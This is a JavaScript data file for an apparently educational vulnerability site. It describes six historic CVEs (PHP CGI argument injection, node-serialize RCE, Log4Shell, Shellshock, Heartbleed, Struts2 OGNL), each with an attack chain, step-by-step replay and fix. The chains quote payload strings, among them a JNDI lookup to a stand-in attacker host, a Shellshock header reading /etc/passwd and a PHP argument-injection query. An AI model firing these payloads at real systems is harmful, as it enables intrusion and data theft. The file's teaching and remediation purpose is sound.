/* LearnVulCode — real-world CVE group (flexible layout: brief + replay chain + fix).
 * All exploit effects are SIMULATED client-side for education. Nothing is executed.
 * chain = ordered visual nodes revealed by replay; replay steps use {upto} / {fix}.
 */
window.LVC = window.LVC || {};

LVC.cves = [
  {
    id: 'php2shell', isCve: true,
    cve: 'CVE-2024-4577', name: 'PHP CGI Argument Injection (php2shell)', short: 'php2shell',
    year: 2024, cvss: 9.8, severity: 'CRITICAL', accent: '#a78bfa', icon: 'terminal',
    tagline: 'A soft hyphen becomes a dash becomes a shell.',
    product: 'PHP (CGI mode) on Windows', affected: 'PHP 8.3 < 8.3.8, 8.2 < 8.2.20, 8.1 < 8.1.29 (Windows CGI)',
    description:
      "On Windows, PHP-CGI is exposed to argument injection because the OS 'Best-Fit' charset mapping converts a " +
      "soft hyphen (0xAD) into a real dash. An attacker smuggles PHP CLI arguments (-d auto_prepend_file=php://input) " +
      "through the query string, making the POST body execute as PHP.",
    references: ['https://nvd.nist.gov/vuln/detail/CVE-2024-4577'],
    chain: [
      { t: 'POST /php-cgi.exe?%ADd+allow_url_include=1+%ADd+auto_prepend_file=php://input', k: 'in' },
      { t: 'Windows Best-Fit maps soft hyphen (0xAD) → "-"', k: 'step' },
      { t: 'PHP-CGI reads injected args: -d allow_url_include=1 -d auto_prepend_file=php://input', k: 'step' },
      { t: 'POST body is included & executed as PHP source', k: 'step' },
      { t: 'Remote code execution → webshell', k: 'bad' }
    ],
    replay: [
      { text: 'The attacker sends a POST whose query string hides CLI arguments behind soft hyphens (%AD).', upto: 1 },
      { text: "Windows 'Best-Fit' encoding silently converts the soft hyphen to a real dash before PHP parses it.", upto: 2 },
      { text: 'PHP-CGI now sees -d allow_url_include=1 and -d auto_prepend_file=php://input as legitimate arguments.', upto: 3 },
      { text: 'auto_prepend_file=php://input makes PHP include and execute the raw POST body.', upto: 4 },
      { text: 'Arbitrary PHP runs on the server — full remote code execution.', upto: 5 },
      { text: 'Fix: upgrade PHP; if CGI on Windows is unavoidable, block the payload at the edge.', fix: true }
    ],
    fix: {
      title: 'The Fix — upgrade / block CGI argument injection', language: 'bash',
      body:
`# 1) Upgrade PHP (preferred):
#    >= 8.3.8  /  >= 8.2.20  /  >= 8.1.29
# 2) Avoid PHP-CGI on Windows entirely (use FPM / module).
# 3) Edge mitigation (Apache) if CGI must stay:
RewriteEngine On
RewriteCond %{QUERY_STRING} "^%ad" [OR]
RewriteCond %{QUERY_STRING} "^\\xAD"
RewriteRule "^" "-" [F]`,
      summary: 'Upgrade PHP; prefer FPM over CGI on Windows; reject soft-hyphen query strings at the edge.'
    }
  },

  {
    id: 'node2shell', isCve: true,
    cve: 'node-serialize (lib)', name: 'Node unserialize RCE (node2shell)', short: 'node2shell',
    year: 2017, cvss: 9.8, severity: 'CRITICAL', accent: '#facc15', icon: 'braces',
    tagline: 'A function in your JSON runs itself.',
    product: 'node-serialize (npm)', affected: 'node-serialize <= 0.0.4 (unserialize of untrusted data)',
    description:
      "node-serialize's unserialize() revives functions marked with the _$$ND_FUNC$$_ prefix and immediately invokes " +
      "IIFEs. Unserializing attacker-controlled data therefore executes arbitrary JavaScript during parsing — a direct " +
      "path to a reverse shell. (Library vuln without a formal CVE; cf. CVE-2021-21315 for another Node→shell path.)",
    references: ['https://nvd.nist.gov/vuln/detail/CVE-2021-21315'],
    chain: [
      { t: 'Cookie / JSON: {"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'…\')}()"}', k: 'in' },
      { t: 'serialize.unserialize(cookie) revives the function', k: 'step' },
      { t: 'The trailing () IIFE executes immediately during parse', k: 'step' },
      { t: 'child_process.exec spawns a reverse shell', k: 'step' },
      { t: 'Remote code execution as the Node process', k: 'bad' }
    ],
    replay: [
      { text: 'The attacker stores a serialized function (with an IIFE) in a cookie or JSON body.', upto: 1 },
      { text: 'The app calls serialize.unserialize() on that untrusted value.', upto: 2 },
      { text: 'unserialize revives the function and the trailing () runs it immediately.', upto: 3 },
      { text: 'The function body calls child_process.exec — spawning a shell back to the attacker.', upto: 4 },
      { text: 'Arbitrary commands run with the Node process privileges.', upto: 5 },
      { text: 'Fix: never unserialize untrusted data; use JSON.parse and drop node-serialize.', fix: true }
    ],
    fix: {
      title: 'The Fix — JSON instead of unserialize', language: 'javascript',
      body:
`// BEFORE (RCE):
const serialize = require('node-serialize');
const obj = serialize.unserialize(req.cookies.profile);

// AFTER (safe): plain JSON, no function revival
const obj = JSON.parse(req.cookies.profile);
// remove node-serialize from package.json entirely`,
      summary: 'Replace node-serialize with JSON.parse; never revive functions from untrusted input.'
    }
  },

  {
    id: 'log4shell', isCve: true,
    cve: 'CVE-2021-44228', name: 'Log4Shell (Log4j JNDI)', short: 'Log4Shell',
    year: 2021, cvss: 10.0, severity: 'CRITICAL', accent: '#f87171', icon: 'layers',
    tagline: 'One logged string loads remote code.',
    product: 'Apache Log4j 2', affected: 'Log4j 2.0-beta9 … 2.14.1 (JNDI lookup enabled)',
    description:
      "Log4j's message lookup substitution evaluates ${jndi:…} inside logged strings. A single attacker-controlled " +
      "value (User-Agent, username, chat message) that gets logged triggers a JNDI/LDAP request to an attacker server, " +
      "which returns a remote Java class that is loaded and executed.",
    references: ['https://nvd.nist.gov/vuln/detail/CVE-2021-44228'],
    chain: [
      { t: 'Request header  User-Agent: ${jndi:ldap://attacker.test/a}', k: 'in' },
      { t: 'Application logs the header via log4j', k: 'step' },
      { t: 'Log4j message lookup substitutes ${jndi:…}', k: 'step' },
      { t: 'JNDI makes an LDAP request to attacker.test', k: 'step' },
      { t: 'Attacker LDAP returns a remote Java class reference', k: 'step' },
      { t: 'Class is loaded & executed → RCE', k: 'bad' }
    ],
    replay: [
      { text: 'The attacker puts a ${jndi:ldap://…} payload in any value that will be logged.', upto: 1 },
      { text: 'The application logs that value with Log4j.', upto: 2 },
      { text: 'Log4j performs message-lookup substitution and sees the jndi prefix.', upto: 3 },
      { text: 'JNDI reaches out over LDAP to the attacker-controlled server.', upto: 4 },
      { text: 'The attacker server responds with a reference to a malicious Java class.', upto: 5 },
      { text: 'The JVM loads and runs the remote class — remote code execution.', upto: 6 },
      { text: 'Fix: upgrade Log4j; disable lookups / remove the JndiLookup class.', fix: true }
    ],
    fix: {
      title: 'The Fix — upgrade / disable JNDI lookups', language: 'bash',
      body:
`# 1) Upgrade Log4j to >= 2.17.1 (preferred).
# 2) Older 2.x: remove the JndiLookup class from the jar:
zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class
# 3) Or disable message lookups (2.10+):
#    -Dlog4j2.formatMsgNoLookups=true
# 4) Block outbound LDAP/RMI from app servers at the firewall.`,
      summary: 'Upgrade Log4j ≥ 2.17.1; strip JndiLookup or set formatMsgNoLookups; egress-filter LDAP/RMI.'
    }
  },

  {
    id: 'shellshock', isCve: true,
    cve: 'CVE-2014-6271', name: 'Shellshock (Bash env injection)', short: 'Shellshock',
    year: 2014, cvss: 9.8, severity: 'CRITICAL', accent: '#4ade80', icon: 'terminal',
    tagline: 'A function definition with a tail that runs.',
    product: 'GNU Bash', affected: 'Bash ≤ 4.3 (function-import from environment)',
    description:
      "Bash imports function definitions from environment variables. A value like () { :;}; <command> is parsed as a " +
      "function plus trailing commands that Bash executes on startup. Via CGI (HTTP_USER_AGENT) or any env vector, " +
      "this turns a header into arbitrary command execution.",
    references: ['https://nvd.nist.gov/vuln/detail/CVE-2014-6271'],
    chain: [
      { t: 'HTTP request  User-Agent: () { :;}; /bin/cat /etc/passwd', k: 'in' },
      { t: 'CGI exports it as env HTTP_USER_AGENT', k: 'step' },
      { t: 'Bash starts and imports the env "function"', k: 'step' },
      { t: 'Trailing command after }; is executed on startup', k: 'step' },
      { t: 'Command runs → file leak / RCE', k: 'bad' }
    ],
    replay: [
      { text: 'The attacker sends a User-Agent (or any env-carried value) shaped like a Bash function plus a tail.', upto: 1 },
      { text: 'A CGI handler places that value into the environment as HTTP_USER_AGENT.', upto: 2 },
      { text: 'A Bash child process starts and imports function definitions from the environment.', upto: 3 },
      { text: 'Bash executes the commands trailing the function body during import.', upto: 4 },
      { text: 'The injected command runs — reading files or spawning a shell.', upto: 5 },
      { text: 'Fix: patch Bash so imported functions cannot carry trailing commands.', fix: true }
    ],
    fix: {
      title: 'The Fix — patch Bash', language: 'bash',
      body:
`# Update Bash to a patched build (distro security update):
apt-get update && apt-get install --only-upgrade bash
# Verify (should NOT print the injected marker):
env x='() { :;}; echo VULNERABLE' bash -c "echo test"
# Reduce exposure: avoid passing untrusted data into env of shell children.`,
      summary: 'Apply the Bash security update; avoid untrusted values in environment of shell subprocesses.'
    }
  },

  {
    id: 'heartbleed', isCve: true,
    cve: 'CVE-2014-0160', name: 'Heartbleed (OpenSSL over-read)', short: 'Heartbleed',
    year: 2014, cvss: 7.5, severity: 'HIGH', accent: '#f472b6', icon: 'shield',
    tagline: 'Ask for 64KB, get 64KB of someone’s memory.',
    product: 'OpenSSL', affected: 'OpenSSL 1.0.1 … 1.0.1f (TLS heartbeat extension)',
    description:
      "The TLS heartbeat extension lets a peer request a payload echo with a declared length. OpenSSL trusted the " +
      "declared length without checking it against the actual payload, so a 1-byte payload claiming 64KB caused a " +
      "64KB memcpy from process memory — leaking keys, session cookies and credentials.",
    references: ['https://nvd.nist.gov/vuln/detail/CVE-2014-0160'],
    chain: [
      { t: 'TLS heartbeat request: payload=1 byte, declared length=65535', k: 'in' },
      { t: 'OpenSSL trusts declared length (no bounds check)', k: 'step' },
      { t: 'memcpy copies 64KB starting at the 1-byte payload', k: 'step' },
      { t: 'Adjacent process memory is included in the reply', k: 'step' },
      { t: 'Leak: private keys, session tokens, passwords', k: 'bad' }
    ],
    replay: [
      { text: 'The attacker sends a heartbeat with a tiny payload but a huge declared length.', upto: 1 },
      { text: 'OpenSSL fails to validate the declared length against the real payload size.', upto: 2 },
      { text: 'It memcpy’s the declared 64KB from memory, far past the 1-byte payload.', upto: 3 },
      { text: 'The heartbeat reply therefore contains whatever sat next to the payload in memory.', upto: 4 },
      { text: 'Repeated requests leak private keys, session cookies and credentials.', upto: 5 },
      { text: 'Fix: upgrade OpenSSL; bounds-check heartbeat length; revoke & reissue keys/certs.', fix: true }
    ],
    fix: {
      title: 'The Fix — upgrade + bounds check + reissue', language: 'bash',
      body:
`# 1) Upgrade OpenSSL to >= 1.0.1g (or distro backport).
# 2) The patch adds a bounds check before the memcpy:
#    if (1 + 2 + payload_len > s->s3->rrec.length) return 0;  /* silently discard */
# 3) After patching: revoke & reissue TLS certs / keys,
#    invalidate sessions, rotate secrets that may have leaked.`,
      summary: 'Upgrade OpenSSL; the fix bounds-checks heartbeat length; rotate keys/certs/sessions afterwards.'
    }
  },

  {
    id: 'struts2', isCve: true,
    cve: 'CVE-2017-5638', name: 'Struts2 OGNL Injection (Equifax)', short: 'Struts2',
    year: 2017, cvss: 10.0, severity: 'CRITICAL', accent: '#38bdf8', icon: 'globe',
    tagline: 'A bad Content-Type header runs OGNL.',
    product: 'Apache Struts 2 (Jakarta multipart parser)', affected: 'Struts 2.3.5–2.3.31, 2.5–2.5.10',
    description:
      "When the Jakarta multipart parser rejects a request, Struts builds an error message that evaluates the " +
      "attacker-supplied Content-Type as an OGNL expression. A crafted Content-Type therefore executes arbitrary " +
      "OGNL / commands — the vector behind the Equifax breach.",
    references: ['https://nvd.nist.gov/vuln/detail/CVE-2017-5638'],
    chain: [
      { t: 'Request  Content-Type: %{(#cmd=\'id\').(#iswin…OGNL…)}  (multipart)', k: 'in' },
      { t: 'Jakarta multipart parser rejects the malformed type', k: 'step' },
      { t: 'Struts error handling evaluates Content-Type as OGNL', k: 'step' },
      { t: 'OGNL expression invokes Runtime.exec', k: 'step' },
      { t: 'Command executes → RCE', k: 'bad' }
    ],
    replay: [
      { text: 'The attacker sends a multipart request whose Content-Type is an OGNL payload.', upto: 1 },
      { text: 'The Jakarta multipart parser fails to parse the malformed Content-Type.', upto: 2 },
      { text: 'Struts’ error message path evaluates the Content-Type string as OGNL.', upto: 3 },
      { text: 'The OGNL expression reaches Runtime.exec and runs the attacker’s command.', upto: 4 },
      { text: 'Arbitrary command execution on the application server.', upto: 5 },
      { text: 'Fix: upgrade Struts; validate / reject unexpected Content-Type values.', fix: true }
    ],
    fix: {
      title: 'The Fix — upgrade Struts / validate Content-Type', language: 'bash',
      body:
`# 1) Upgrade Struts to >= 2.3.32 or >= 2.5.10.1.
# 2) Interim: reject requests whose Content-Type is not an
#    expected multipart value before they reach the parser.
# 3) Run the app with least privilege; egress-filter to limit
#    post-exploitation callbacks.`,
      summary: 'Upgrade Struts; the fix stops evaluating Content-Type as OGNL in error messages.'
    }
  }
];

LVC.getCve = function (id) { return LVC.cves.find(function (c) { return c.id === id; }) || null; };
